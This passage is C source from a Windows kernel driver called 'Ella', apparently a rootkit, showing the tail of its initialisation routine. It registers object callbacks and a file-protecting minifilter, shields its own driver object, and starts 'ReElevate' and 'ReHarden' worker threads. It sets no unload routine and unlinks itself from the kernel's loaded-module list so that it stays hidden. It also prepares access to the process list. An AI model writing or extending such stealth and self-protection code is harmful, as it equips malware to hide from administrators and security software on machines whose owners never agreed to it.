            for (ULONG i = 0; i < cfg.Count; i++) cfg.Entries[i] = g_PresetEntries[i];
            cfg.UserModified = FALSE;
            SaveBootConfigToDiskKernel(&cfg);
        }
        KIRQL i;
        KeAcquireSpinLock(&g_BootConfigLock, &i);
        RtlCopyMemory(&g_BootConfig, &cfg, sizeof(BOOT_CONFIG));
        KeReleaseSpinLock(&g_BootConfigLock, i);
        ELLA_LOG("[Ella] Boot config loaded: %lu entries (defaults=%d)\n", cfg.Count, !loaded);
    }

    {
        PEX_PUSH_LOCK lk = EnsureLockResolved();
        if (lk) ELLA_LOG("[Ella] ActiveProcessLinks lock ready\n");
        else    ELLA_LOG("[Ella] ActiveProcessLinks lock unavailable\n");
    }

    /* ---- Device + symbolic link ---- */
    UNICODE_STRING dn, sl;
    RtlInitUnicodeString(&dn, L"\\Device\\Ella");
    RtlInitUnicodeString(&sl, L"\\DosDevices\\Ella");
    NTSTATUS st = IoCreateDevice(DriverObject, 0, &dn, FILE_DEVICE_UNKNOWN,
        FILE_DEVICE_SECURE_OPEN, FALSE, &g_DeviceObject);
    if (!NT_SUCCESS(st)) {
        ELLA_LOG("[Ella] IoCreateDevice failed: 0x%08X\n", st);
        goto fail_reg;
    }
    st = IoCreateSymbolicLink(&sl, &dn);
    if (!NT_SUCCESS(st)) {
        ELLA_LOG("[Ella] IoCreateSymbolicLink failed: 0x%08X\n", st);
        goto fail_dev;
    }

    {
        UNICODE_STRING n1 = RTL_CONSTANT_STRING(L"PsSuspendProcess");
        UNICODE_STRING n2 = RTL_CONSTANT_STRING(L"PsResumeProcess");
        g_PsSuspendProcess = (pPsSuspendProcess)MmGetSystemRoutineAddress(&n1);
        g_PsResumeProcess = (pPsResumeProcess)MmGetSystemRoutineAddress(&n2);
        ELLA_LOG("[Ella] PsSuspend=%p PsResume=%p\n",
            g_PsSuspendProcess, g_PsResumeProcess);
    }

    DriverObject->MajorFunction[IRP_MJ_CREATE] = DispatchCreate;
    DriverObject->MajorFunction[IRP_MJ_CLOSE] = DispatchClose;
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = DispatchIoctl;
    DriverObject->DriverUnload = NULL;

    /* ---- Ob callbacks: non-fatal if registration fails ---- */
    {
        NTSTATUS obSt = RegisterObCallbacks();
        if (!NT_SUCCESS(obSt)) {
            g_ObCallbacksRegistered = FALSE;
            ELLA_LOG("[Ella] ObRegisterCallbacks failed: 0x%08X — continuing without ObCallbacks\n", obSt);
        }
        else {
            g_ObCallbacksRegistered = TRUE;
            ELLA_LOG("[Ella] ObCallbacks registered\n");
        }
    }

    /* ---- Gap 2: protect driver object (non-fatal) ---- */
    {
        NTSTATUS drvSt = EllaProtectDriverObject();
        if (!NT_SUCCESS(drvSt))
            ELLA_LOG("[Ella] Driver object protection failed: 0x%08X\n", drvSt);
        else
            ELLA_LOG("[Ella] Driver object protected\n");
    }

    /* ---- Minifilter registration ---- */
    st = FltRegisterFilter(DriverObject, &EllaRegistration, &g_Filter);
    if (NT_SUCCESS(st)) {
        st = FltStartFiltering(g_Filter);
        if (!NT_SUCCESS(st)) {
            FltUnregisterFilter(g_Filter);
            g_Filter = NULL;
            ELLA_LOG("[Ella] FltStartFiltering failed: 0x%08X\n", st);
        }
        else {
            ELLA_LOG("[Ella] Minifilter started\n");
        }
    }
    else {
        ELLA_LOG("[Ella] FltRegisterFilter failed: 0x%08X\n", st);
    }

    /* ---- Gap 3: capture file IDs after filter is live ---- */
    if (g_Filter) {
        CaptureProtectedFileIds();
        ELLA_LOG("[Ella] Protected file IDs captured\n");
    }

    /* ---- Process notify ---- */
    st = PsSetCreateProcessNotifyRoutineEx(ProcessNotifyCallbackEx, FALSE);
    if (!NT_SUCCESS(st))
        ELLA_LOG("[Ella] PsSetCreateProcessNotifyRoutineEx -> 0x%08X\n", st);

    /* ---- Background threads ---- */
    HANDLE hT = NULL;
    if (NT_SUCCESS(PsCreateSystemThread(&hT, THREAD_ALL_ACCESS, NULL, NULL, NULL, BootConfigWorker, NULL))) ZwClose(hT);
    if (NT_SUCCESS(PsCreateSystemThread(&hT, THREAD_ALL_ACCESS, NULL, NULL, NULL, ReElevateWorker, NULL))) ZwClose(hT);
    if (NT_SUCCESS(PsCreateSystemThread(&hT, THREAD_ALL_ACCESS, NULL, NULL, NULL, ReHardenWorker, NULL))) ZwClose(hT);

    /* ---- Auto-hide Ella from PsLoadedModuleList ---- */
    if (DriverObject->DriverStart) {
        g_DriverBase = DriverObject->DriverStart;

        /* We pass FALSE for ForceUnsafe so it fails safely if the lock isn't resolved */
        NTSTATUS hideSt = HideDriverFromModuleListEx(g_DriverBase, FALSE);

        if (hideSt == STATUS_SUCCESS) {
            ELLA_LOG("[Ella] Driver auto-hidden from PsLoadedModuleList\n");
        }
        else if (hideSt == STATUS_ELLA_LOCK_UNAVAILABLE) {
            ELLA_LOG("[Ella] Auto-hide skipped: PsLoadedModuleResource lock unavailable\n");
        }
        else if (hideSt == STATUS_ELLA_ALREADY_HIDDEN) {
            ELLA_LOG("[Ella] Driver was already hidden\n");
        }
        else {
            ELLA_LOG("[Ella] Auto-hide failed: 0x%08X\n", hideSt);
        }
    }

    ELLA_LOG("[Ella] Loaded\n");
    return STATUS_SUCCESS;

fail_dev:
    IoDeleteSymbolicLink(&sl);
    IoDeleteDevice(g_DeviceObject);
    g_DeviceObject = NULL;
fail_reg:
    EllaUnregisterRegCallback();
    return st;
}